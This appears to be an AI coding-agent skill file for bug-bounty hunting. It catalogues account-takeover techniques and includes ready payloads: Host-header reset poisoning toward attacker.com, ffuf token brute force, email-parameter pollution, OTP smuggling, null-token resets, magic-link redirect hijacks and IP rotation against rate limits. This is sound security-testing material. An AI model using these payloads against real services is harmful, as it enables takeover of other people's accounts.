---
name: ato
description: "Hunt account takeover taxonomy — 9 distinct paths to ATO, plus chains. Paths: (1) password reset flaws (host header injection redirects token to attacker, predictable token, token leaked in referer, race condition on reset link), (2) email change without re-auth, (3) OAuth account-link CSRF, (4) MFA bypass (per mfa-bypass), (5) session-fixation, (6) JWT manipulation, (7) password change without step-up (chain with password oracle), (8) social-recovery question abuse, (9) SSO subdomain takeover. Chain primitives: cookie theft + password oracle + missing step-up = persistent ATO; OAuth open redirect + redirect_uri = auth code theft = ATO; subdomain takeover at OAuth redirect_uri = ATO. Validate: actual account takeover demonstration on test account B from attacker A's session. Real paid examples for each path. Use when hunting ATO chains, when testing password reset / email change / MFA / OAuth / session, when chaining primitives toward Critical."
---

# ato — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-ato`, `bug-bounty §ATO -- Account Takeover (Complete Taxonomy)`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from ato) ═══

## 13. ATO — ACCOUNT TAKEOVER TAXONOMY

### Path 1: Password Reset Poisoning
```bash
POST /forgot-password
Host: attacker.com          # or X-Forwarded-Host: attacker.com
email=victim@company.com
# Reset link sent to attacker.com/reset?token=XXXX
```

### Path 2: Reset Token in Referrer Leak
```
GET /reset-password?token=ABC123
→ page loads: <script src="https://analytics.com/track.js">
→ Referer: https://target.com/reset-password?token=ABC123 sent to analytics
```

### Path 3: Predictable / Weak Reset Tokens
```bash
# Brute force 6-digit numeric token
ffuf -u "https://target.com/reset?token=FUZZ" \
     -w <(seq -w 000000 999999) -fc 404 -t 50
```

### Path 4: Token Not Expiring
```
Request token → wait 2 hours → still works? = bug
Request token #1 → request token #2 → use token #1 → still works? = bug
```

### Path 5: Email Change Without Re-Auth
```bash
PUT /api/user/email
{"new_email": "attacker@evil.com"}   # no current_password required
```

### ATO Priority Chain
- Critical: no-user-interaction ATO
- High: requires one email click OR existing session
- Medium: requires phishing + user interaction
- Low: requires attacker to be MitM

---

## Related Skills & Chains

- **`idor`** — The most reliable ATO primitive that requires no email control and no race. Chain primitive: `PATCH /api/users/{victim_uid}` with attacker session + victim UID + `{"email":"attacker@evil.com"}` → trigger password reset → reset email arrives at attacker → full ATO with zero victim interaction (Critical path).
- **`mfa-bypass`** — Password reset / email change without re-auth is only Critical if it bypasses MFA too. Chain primitive: password-change endpoint accepts new password without current-password challenge AND without MFA step-up → cookie theft (XSS or token leak) + password oracle (timing diff on login) → set new password from stolen cookie → MFA-less ATO from any IP/device.
- **`oauth`** — OAuth misconfigurations are the highest-yield no-interaction ATO path. Chain primitive: OAuth `redirect_uri` validation accepts subdomain match (`*.target.com`) + `subdomain` reveals a dangling CNAME on `staging.target.com` → claim that subdomain on Heroku/S3 → host an OAuth callback there → victim clicks crafted authorize URL → code lands on attacker subdomain → exchange for token → ATO.
- **`misc`** — Host-header injection on password reset is the canonical Path 1 primitive. Chain primitive: `POST /forgot-password` with `Host: attacker.com` (or `X-Forwarded-Host`) → reset email constructs link from request Host header → link points to `attacker.com/reset?token=XXXX` → victim clicks → token leaked to attacker → ATO.
- **`security-arsenal`** — Pull the Password-Reset Bypass Tables for host-header variants (`X-Forwarded-Host`, `X-Host`, `X-HTTP-Host-Override`, dual-Host smuggling), token-entropy payloads (sequential numeric, time-based predictable), and the always-rejected list for "rate-limit on /forgot-password" reports.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on an ATO that requires the victim to click a link AND enter credentials AND complete CAPTCHA. The reproducibility step (10-minute fresh-browser walkthrough on test account B from attacker A's session) is what separates Critical-paid from Self-XSS-tier rejected.

---

# ═══ Part 2 — Field notes (from bug-bounty) ═══

## ATO -- Account Takeover (Complete Taxonomy)

### Path 1: Password Reset Poisoning (Host Header Injection)
```bash
POST /forgot-password
Host: attacker.com
Content-Type: application/x-www-form-urlencoded
email=victim@company.com
# If reset link = https://attacker.com/reset?token=XXXX -> ATO
# Also try: X-Forwarded-Host, X-Host, X-Forwarded-Server
```

### Path 2: Reset Token in Referrer Leak
After clicking reset link, if page loads external resources -> token in Referer header to external domain.

### Path 3: Predictable / Weak Reset Tokens
```bash
# If token < 16 hex chars or numeric only -> brute-forceable
ffuf -u "https://target.com/reset?token=FUZZ" -w <(seq -w 000000 999999) -fc 404 -t 50
```

### Path 4: Token Not Expiring / Reuse
Request token -> wait 2 hours -> use it -> still works? Request token #1 -> request token #2 -> use token #1 -> still works?

### Path 5: Email Change Without Re-Authentication
```bash
PUT /api/user/email
{"new_email": "attacker@evil.com"}
# If no current_password required -> attacker changes email -> locks out victim
```

### Path 6: OAuth Account Linking Abuse
Can you link an OAuth account from a different email to an existing account?

### Path 7: Session Fixation
GET /login -> note Set-Cookie session=XYZ -> Log in -> does session ID change? If not = fixation.

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/features-abuse.md`
- `~/.claude/skills/sec-88/references/web-recon-auth.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

This skill now covers the full account-takeover surface: the original 9-path taxonomy plus three folded HackTricks cards that go deep on reset/recovery, registration, and the broader ATO catalogue.

**Map — folded cards by cluster**

- **Reset & recovery flows**
  - *Reset/Forgotten Password Bypass* (`reset-password.md`) — token leakage, Host poisoning variants, email-parameter pollution, predictable/reusable tokens, missing ownership binding, `skipOldPwdCheck`.
- **Signup & pre-auth takeover**
  - *Registration & Takeover Vulnerabilities* (`registration-vulnerabilities.md`) — duplicate-registration canonicalization, OTP/magic-link weaknesses, pre-hijacking merges, registration-upsert pre-auth ATO.
- **General ATO catalogue (post-auth & session)**
  - *Account Takeover* (`account-takeover.md`) — weak email-change confirmation, Unicode/parser disagreement, predictable SSO bearer cookies, magic-link/QR cross-device abuse, response manipulation, trusted-device cookie theft.

**Overlap & dedup** (nothing deleted — this is routing only)

- Password-reset: original Part 1 Paths 1–4 and Part 2 Paths 1–4 are the quick fingerprint list; `reset-password.md` is the superset. Treat the **card as primary** for reset mechanics, the original paths as a **supplementary** fast-scan index.
- Email-change / OAuth-link / session-fixation: original Part 2 Paths 5–7 are terse; `account-takeover.md` restates and extends them — card is **primary**, original is **supplementary**.
- The 2026-12-03 "Added from completeness review" block under the Account Takeover card patches gaps (Host-header poisoning, attribute-only login XSS keylogging, cookie fixation) — read it alongside that card.

**Strictly broader — go to the card**

- For any reset-flow test, `reset-password.md` supersedes Paths 1–4.
- For signup/verification/pre-hijacking, `registration-vulnerabilities.md` is net-new; the original skill has no equivalent section.

## Cross-references (full text lives in the sibling skill)

- `2fa-bypass.md` — primary home: `mfa-bypass` skill
- `captcha-bypass.md` — primary home: `captcha-bypass` skill
- `cookie-tossing.md` — primary home: `cookie-security` skill
- `email-injections.md` — primary home: `email-injection` skill
- `hacking-with-cookies.md` — primary home: `cookie-security` skill
- `idor.md` — primary home: `idor` skill
- `iframes-in-xss-and-csp.md` — primary home: `xss` skill
- `oauth-to-account-takeover.md` — primary home: `oauth` skill
- `open-redirect.md` — primary home: `open-redirect` skill
- `orm-injection.md` — primary home: `sqli` skill
- `parameter-pollution.md` — primary home: `parameter-pollution` skill
- `phone-number-injections.md` — primary home: `phone-number-injection` skill
- `postmessage-vulnerabilities.md` — primary home: `postmessage` skill
- `rate-limit-bypass.md` — primary home: `rate-limit-bypass` skill
- `referer-header-and-referrer-policy.md` — primary home: `special-http-headers` skill
- `unicode-normalization.md` — primary home: `unicode-normalization` skill
- `uuid-insecurities.md` — primary home: `idor` skill

## Cards

<!-- card:account-takeover.md -->
### ▸ Account Takeover
*source: `methodology/cards/vuln/account-takeover.md`*

# Account Takeover

`pentesting-web/account-takeover.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/account-takeover.md)

> Catalogue of ATO paths: weak email-change confirmation, Unicode/parser disagreement, token/link reuse, pre-ATO, CORS/CSRF/XSS, predictable SSO bearer cookies, magic-link abuse, QR/cross-device login, response manipulation, session-timeout and trusted-device cookie theft.

## Fire when you see (fingerprints)
- Email-change flow without re-auth / without secondary verification
- Login/reset/invite accepting user-supplied email echoed into mail or IdP callback
- Social/OAuth/OIDC login; federated identity bound to raw input email
- Post-login cookies with 13-digit timestamps, sequential values, trivially-encoded IDs (no MAC)
- SSO ticket + app-tag/source-product cookie; /j_security_check, SAML/OIDC bridge
- Magic-link endpoints: /api/auth/magic-link accepting redirect_url/next/return_to/callback
- QR / device-code login: qrId, device_code, polling/status endpoints, 'approve on phone'
- Auth response reduced to boolean {"success":true/false}
- Trusted-device cookie SameSite=None long-lived (machine_id); batch/chained API with {result=name:$.path}
- Client-side-only idle/absolute session timeout (JS timer redirect)


## Detection
- Change email to victim, examine confirmation strength; test no-secondary-verification on email change
- Register Unicode-confusable email (vićtim@gmail.com) / attack domain part victim@ćompany.com
- Hunt old reset/magic links via gau/wayback/scan.io; test reuse after email change / 2nd browser
- Inspect post-login cookies for low-entropy/timestamp bearer values; test product-specific SSO override
- Send impossible-historical SSO ticket + mismatched app tag to protected path, look for branch-specific Set-Cookie cleanup (safe reachability probe)
- Magic-link: fetch cookieless GET/HEAD like a scanner (curl -A Mozilla) and check if action performed / token burned
- QR: reuse qrId/device_code from 2nd browser; swap session IDs between accounts; brute short identifiers
- Response manipulation: flip false->true, status->200, body->{"success":true}
- Session timeout: replay saved cookie from curl/Repeater after idle/absolute limit and after logout


## Exploitation
- Weak email-change confirmation -> change to victim then confirm
- Unicode normalization / collation-vs-mailer disagreement -> artifact bound to attacker address
- Reset/magic link reuse; pre-account takeover (sign up victim email before OAuth confirm)
- CORS misconfig steal / CSRF to change creds / XSS steal cookies+storage
- Predictable SSO bearer cookie replay (System.currentTimeMillis derived) with staged two-step login replay
- Magic link redirect_url hijack / token in URL stolen by attacker landing page
- Mail-scanner one-click GET auto-approves login/email-change/transfer/invite
- Security-question reset trusting client username (UPDATE WHERE user_name=?) then login via injected answers
- QR/cross-device: unbound session approval, reusable code, predictable/attacker qrId
- Response manipulation client-side boolean auth
- Trusted-device cookie theft via batch API JSON-path copy into writable sink (Facebook Graph batch machine_id)
- Old cookies revalidating after logout/re-login


## Escalation
- Email takeover -> password reset -> full ATO
- Security-question overwrite on admin -> inherit admin $_SESSION dashboards / stream-wrapper RCE features
- Stolen trusted-device cookie -> relaxed 'no email/phone' recovery -> add attacker email w/o password/2FA
- Predictable SSO cookie -> cross-product auth principal -> protected 200 vs 302
- Enumerated usernames -> password spraying FTP/SSH


## Bypasses
- Unicode variant in domain part when IdP ASCII-normalizes but platform doesn't
- Mismatched app-tag cookie forces cross-product SSO resolver branch
- Two-step SSO: first request only stages identity; replay returned auto-submit form to establish principal
- X-Forwarded-For override where proxy-trust lets attacker spoof victim source IP
- Cookieless scanner fetch bypasses need for victim click
- Mobile custom-scheme / Branch deep-link / unverified Universal Link intercepts magic token
- Hidden iframe sends victim's trusted-device cookie for batch leak


## Payloads
```
POST /api/auth/magic-link {"email":"victim@target.tld","redirect_url":"https://attacker.tld/callback"}
GET /protected.do Cookie: CUSTOM_SSO_TICKET=<candidate>; CUSTOM_SSO_APP_TAG_NAME=<other-product>
username=admin_ef01cab31aa&new_answer1=A&new_answer2=B&new_answer3=C (security-question overwrite)
curl -s -I 'https://target.tld/auth/approve?id=<ID>&token=<TOKEN>' (scanner emulation)
Facebook Graph batch: [{...oauth access_token...name:leaker},{post body:message={result=leaker:$.machine_id}}]
Response body -> {"success":true} or {}
```


## Tools
- Burp Suite / Repeater
- gau, wayback, scan.io
- curl (cookieless scanner emulation)
- Rate Limit Bypass techniques (for SSO millisecond window)


## Notes
- CVE-2026-11374 (predictable SSO millisecond cookie) cited as hard-to-exploit (victim-IP-bound, rolling throttle)
- Microsoft Defender Safe Links detonates URLs pre-delivery; RFC 8058 moved unsubscribe to POST for this reason
- OWASP timeouts: idle 2-5min high-value / 15-30min low-risk; absolute 4-8h office use
- DATR/machine_id Facebook batch cookie-steal (ysamm) is the trusted-device example


## Related
- unicode-injection/unicode-normalization.md
- cors-bypass.md
- csrf-cross-site-request-forgery.md
- xss-cross-site-scripting/
- hacking-with-cookies/
- reset-password.md
- oauth-to-account-takeover.md
- rate-limit-bypass.md
- hacking-jwt-json-web-tokens.md#duration
- 403-and-401-bypasses.md#stale-authorization



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Host Header Injection / Password Reset Poisoning: raw has a dedicated 'Host Header Injection' section (Host, proxy-header, combined-header, resend-link checks via reset-password.md#password-reset-poisoning) as a distinct ATO vector. Card never mentions host-header poisoning at all — not in fingerprints, detection, or exploitation. Add a line: poison Host/X-Forwarded-Host on password-reset to redirect the token link to attacker origin.
- Attribute-only login-page XSS keystroke exfil: raw ref[1] describes a specific decisive primitive — attribute-only reflected payload on a login page hooks document.onkeypress and exfiltrates keystrokes via new Image().src to steal credentials WITHOUT form submission (WAF-evasive). Card collapses all XSS to 'steal cookies+storage', dropping this named workflow a hunter would otherwise test on login forms.
- Cookie fixation via limited XSS / subdomain takeover: raw 'Same Origin + Cookies' section covers fixating cookies (not just stealing them) through a limited XSS or subdomain takeover to compromise the victim account. Card only lists 'old cookies revalidating' and 'XSS steal cookies' — the fixation angle (write/pin a known cookie into victim context) is absent.

---

<!-- card:registration-vulnerabilities.md -->
### ▸ Registration & Takeover Vulnerabilities
*source: `methodology/cards/vuln/registration-vulnerabilities.md`*

# Registration & Takeover Vulnerabilities

`pentesting-web/registration-vulnerabilities.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/registration-vulnerabilities.md)

> Account-takeover surface across signup/verification/reset flows: duplicate-registration canonicalization, OTP/magic-link weaknesses, pre-hijacking merges, password-reset poisoning/IDOR/email-parameter abuse, and registration-upsert pre-auth ATO.

## Fire when you see (fingerprints)
- Signup, SSO-link, email/phone-change, password-reset endpoints (harvest from JS/mobile bundles)
- Welcome email containing the chosen password, or 'forgot password' returning current password
- API profile/export/admin responses with a password field (cleartext or reversible/Base64)
- Numeric OTP (4-6 digit) or magic-link verification endpoints
- JSON verify endpoints accepting code arrays or duplicate params
- Registration handler that upserts on existing email (GET returns 'Only POST request is allowed.')


## Detection
- Duplicate registration: reuse existing username/email with dots, +subaddressing, case, unicode confusables, trailing whitespace, victim@a.com@b.com nesting
- Username enumeration via differing errors/status/timing/autofill/invite flows
- OTP brute: ffuf JSON FUZZ against /api/verify with -fr 'Invalid|Too many attempts'; Turbo Intruder concurrent 6-digit flood
- Multi-value OTP smuggling: code=000000&code=123456, {"code":["000000","123456"]}, otp=..&one_time_code=.., comma/pipe-separated
- Reset token leak via Referer: open reset link, click 3rd-party link, intercept Referer for token
- Registration-upsert: fuzz /parents/application/v4/admin/FUZZ then POST {"email":"victim","password":"New@123"}


## Exploitation
- Registration-as-reset (upsert ATO): POST signup with victim email+new password overwrites victim credentials pre-auth, no token/OTP
- Password reset via email parameter pollution/array/CC/BCC/separator to redirect token to attacker
- IDOR on change-password API: edit email/UserID in POST body to reset victim
- Weak/guessable reset token (timestamp/userid/email-derived, reusable, non-expiring)
- Leaking reset token in server response then use in reset URL
- Username-collision reset (register 'admin ' with whitespace -> reset returns victim's token; CTFd CVE-2020-7245)
- Pre-hijacking: classic-federated merge, unexpired session, trojan identifier, unexpired email-change, non-verifying IdP (email_verified=false)
- ATO via XSS cookie theft, HTTP request smuggling redirect to collaborator, CSRF password change, JWT user-id/signature edit


## Escalation
- Any oracle -> full account takeover demonstrated on controlled test account B
- Pre-hijacking: attacker retains access after victim registers/resets
- OTP race: simultaneous valid-OTP submit yields verified attacker account while victim flow also succeeds
- Contact-discovery presence oracle -> mass enumeration (WhatsApp >100M lookups/hr) -> targeted phishing/SIM-swap


## Bypasses
- Email canonicalization: Gmail dots/subaddressing (v.ic.tim@, victim+1@), case-insensitive local-part, unicode homoglyphs + soft hyphen ­
- Disposable-email blocklist bypass via victim+mailinator@gmail.com subaddressing
- Sequential OTP lockout bypassed by parallel/concurrent guessing + IP/header rotation
- Host header poisoning on verification/reset links to complete on attacker host


## Payloads
```
{"email":"victim@example.com","password":"New@12345"}
email=victim@mail.com&email=hacker@mail.com
{"email":["victim@mail.com","hacker@mail.com"]}
email=victim@mail.com%0A%0Dcc:hacker@mail.com
code=000000&code=123456 ; {"code":["000000","123456"]}
https://example.com/v3/user/password/reset?resetToken=[TOKEN]&email=[MAIL]
username with leading/trailing whitespace: "admin "
```


## Tools
- ffuf (OTP/endpoint fuzzing)
- Burp Turbo Intruder (concurrent OTP flooding, race)
- smuggler.py (request-smuggling ATO detection)
- badsecrets/jwt tooling (adjacent)


## Notes
- Long password (>200) = DoS; test account-creation rate limits
- Password stored recoverably (CWE-257) is a finding if app can return original by any path; temporary random emailed password is weaker separate issue
- Microsoft pre-hijacking research (MSRC May 2022) documents the 5 merge classes
- After reset/email-change verify: all sessions invalidated, pending changes cancelled, linked IdPs re-verified


## Related
- oauth-to-account-takeover.md
- saml-attacks/
- sql-injection/index.html
- reset-password.md
- race-condition.md
- email-injections.md
- 2fa-bypass.md
- rate-limit-bypass.md
- captcha-bypass.md
- phone-number-injections.md
- hacking-jwt-json-web-tokens.md

---

<!-- card:reset-password.md -->
### ▸ Reset/Forgotten Password Bypass
*source: `methodology/cards/vuln/reset-password.md`*

# Reset/Forgotten Password Bypass

`pentesting-web/reset-password.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/reset-password.md)

> Weaknesses in forgot-password/reset flows (token leakage, host poisoning, email-parameter pollution, predictable/reusable tokens, missing ownership binding) that let an attacker reset or take over arbitrary accounts.

## Fire when you see (fingerprints)
- /forgot-password, /resetPassword, /reset.php, /api/v1/account/forgot-password endpoints
- email= / password reset form taking email, token, userId, username, accountId params
- reset email containing link built from Host header; absolute URL in mail body
- API JSON response returning resetToken/tempToken/recoveryCode or tokenExpiry
- separate 'validate token' step then separate 'change password' step
- 4-digit (or shorter) OTP / recovery_code with per-session attempt counter
- UUIDv1 tokens; sequential or timestamp-derivable reset tokens
- action=change_password style dispatcher params; skipOldPwdCheck code paths
- registration endpoint that upserts on existing email


## Detection
- Request reset, click link, DO NOT reset, browse to 3rd-party site with Burp on, inspect Referer for token
- Modify Host / X-Forwarded-Host / Forwarded / X-Host / X-Original-Host on reset request and check email link host
- Add second email param via &, %20, |, comma, %0a%0dcc:, %0a%0dbcc:, JSON array, email[]= array, nested object
- Request multiple reset links in parallel and diff tokens for reuse/increment/predictability (Burp Sequencer)
- Submit expired token at both UI validate step and JSON/API change step
- Open same reset link in two browsers / send two parallel POST /reset with same token different passwords (race)
- Keep your own valid token but swap email/userId/username to victim's
- Send tempToken as null, "", "null", or omit field entirely (missing token-generated check)
- Inspect forgot-password JSON / GraphQL / websocket / verbose errors for leaked token
- Brute-force token with IP-Rotator against rate limits


## Exploitation
- Referer token leak -> redeem victim's leaked reset token
- Host header poisoning -> token-bearing link routed through attacker domain (mail scanner may auto-fetch)
- Email parameter pollution -> reset mail delivered to attacker as cc/bcc/second recipient
- Direct credential change via API params (email+password change endpoint)
- Token prediction/brute-force (timestamp, userID, email, UUIDv1)
- Race/reuse of one-time token -> set two passwords or reuse supposedly single-use link
- Token+victim-identifier confusion -> token validated but victim id selects which account changes
- Token disclosure in API response -> ATO without mailbox access
- Missing 'token was generated' check -> null/empty token resets fresh accounts
- OTP rate-limit bypass by rotating session token then random-guessing 4-digit OTP
- skipOldPwdCheck pre-auth change_password dispatcher -> reset arbitrary account
- Registration-as-password-reset upsert -> pre-auth ATO on existing email


## Escalation
- Reset token leak/poison -> full account takeover
- Pre-auth change_password / registration upsert -> takeover of admin accounts
- Chain with session-not-invalidated-on-reset to retain victim's live sessions


## Bypasses
- Mail security scanners / preview services auto-fetch the attacker link (no victim click needed)
- Try poisoning on both first request and 'resend reset link' endpoint - often only one is vulnerable
- Change victim identifier only in the second (change-password) request when flow is two-step
- Content-type conversion x-www-form-urlencoded->JSON / multipart->JSON to trigger late recipient splitting
- Session rotation to reset per-session OTP attempt counter
- IP-Rotator to defeat IP-based rate limits on token brute-force


## Payloads
```
email=victim@email.com&email=attacker@email.com
email="victim@mail.tld%0a%0dcc:attacker@mail.tld"
{"email":["victim@mail.tld","attacker@mail.tld"]}
email[]=victim@mail.tld&email[]=attacker@mail.tld
Host: attacker.com / X-Forwarded-Host: attacker.com on POST /reset.php
{"user":{"email":"victim@example.com","tempToken":null,"password":"NewP@ssw0rd!"}}
action=change_password&user_name=admin&confirm_new_password=NewP@ssw0rd!
POST /doRegistrationEntries {"email":"victim@example.com","password":"New@12345"}
```


## Tools
- Burp Suite (intercept/repeater)
- Burp Sequencer (token randomness)
- Turbo Intruder (parallel issuance/reuse)
- guidtool (UUID analysis/generation)
- IP-Rotator
- gau / wayback (find more reset links)


## Notes
- CVE-2023-7028 (GitLab) referenced as email-parameter reset ATO
- Patch guidance: use $_SERVER['SERVER_NAME'] not HTTP_HOST; bind token to account server-side; invalidate sessions after change
- VTENEXT 25.02 skipOldPwdCheck chain and Flowise token-disclosure (GHSA-wgpv-6j63-x5ph) cited


## Related
- race-condition.md
- uuid-insecurities.md
- registration-vulnerabilities.md (password stored in recoverable format)
- account-takeover.md

---

